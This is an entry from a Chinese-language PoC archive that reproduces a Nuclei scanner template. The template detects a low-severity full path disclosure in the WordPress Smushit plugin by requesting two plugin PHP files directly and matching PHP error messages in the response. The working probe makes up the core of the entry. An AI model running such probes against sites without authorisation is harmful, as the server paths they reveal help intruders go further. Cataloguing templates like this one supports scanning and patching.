---
title: 'wp-smushit-fpd: WP Smushit - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: wp-smushit
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-smushit-fpd.yaml
biupoc_url: https://poc.biu.life/ti/h1oENseC-aUqKhHijMkyMFz0LbIBN5BuNAdtvesGFczTP_Flosj-lYvXPLWMhB8p9rYqki1z8vIH223fi5IXkCbVaKA
references:
- https://pentest-tools.com/vulnerabilities-exploits/wp-smushit-full-path-disclosure_28396
- https://patchstack.com/database/wordpress/plugin/wp-smushit
- https://wpscan.com/vulnerability/7ca01ae4-abf8-4cf5-9fb0-0dbd836aa62d/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-smushit/smush-image-compression-and-optimization-3170-authenticated-admin-directory-traversal
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://www.invicti.com/web-application-vulnerabilities/wordpress-full-path-disclosure
- https://github.com/advisories/GHSA-jhwr-fg7p-675f
- https://www.cvedetails.com/cve/CVE-2017-15079/
- https://plugins.trac.wordpress.org/browser/wp-smushit
- https://wordpress.org/plugins/wp-smushit/
---

# wp-smushit-fpd: WP Smushit - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h1oENseC-aUqKhHijMkyMFz0LbIBN5BuNAdtvesGFczTP_Flosj-lYvXPLWMhB8p9rYqki1z8vIH223fi5IXkCbVaKA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-smushit
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Smushit WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-smushit-fpd

info:
  name: WP Smushit - Full Path Disclosure
  author: theamanrawat,DhiyaneshDk
  severity: low
  description: |
    Smushit WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain sever file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/wp-smushit/
  metadata:
    verified: true
    max-requests: 1
    publicwww-query: "/wp-content/plugins/wp-smushit/"
  tags: debug,wordpress,wp,wp-plugin,wp-smushit,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-smushit/core/cdn/class-cdn-controller.php"
      - "{{BaseURL}}/wp-content/plugins/wp-smushit/wp-smush.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wp-smushit")'
        condition: and
# digest: 4b0a00483046022100c3367fdee311b769c2b04a9db82ce31855b3246e969e758ff724048ebe0922c5022100fbc1fb737f902a5e575a167756fae69a9df7eb81408f9a03180a0e97d56f4abe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-smushit-fpd-wp-smushit-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-smushit-fpd-wp-smushit-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-smushit-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wp-smushit-full-path-disclosure_28396
- https://patchstack.com/database/wordpress/plugin/wp-smushit
- https://wpscan.com/vulnerability/7ca01ae4-abf8-4cf5-9fb0-0dbd836aa62d/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-smushit/smush-image-compression-and-optimization-3170-authenticated-admin-directory-traversal
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://www.invicti.com/web-application-vulnerabilities/wordpress-full-path-disclosure
- https://github.com/advisories/GHSA-jhwr-fg7p-675f
- https://www.cvedetails.com/cve/CVE-2017-15079/
- https://plugins.trac.wordpress.org/browser/wp-smushit
- https://wordpress.org/plugins/wp-smushit/
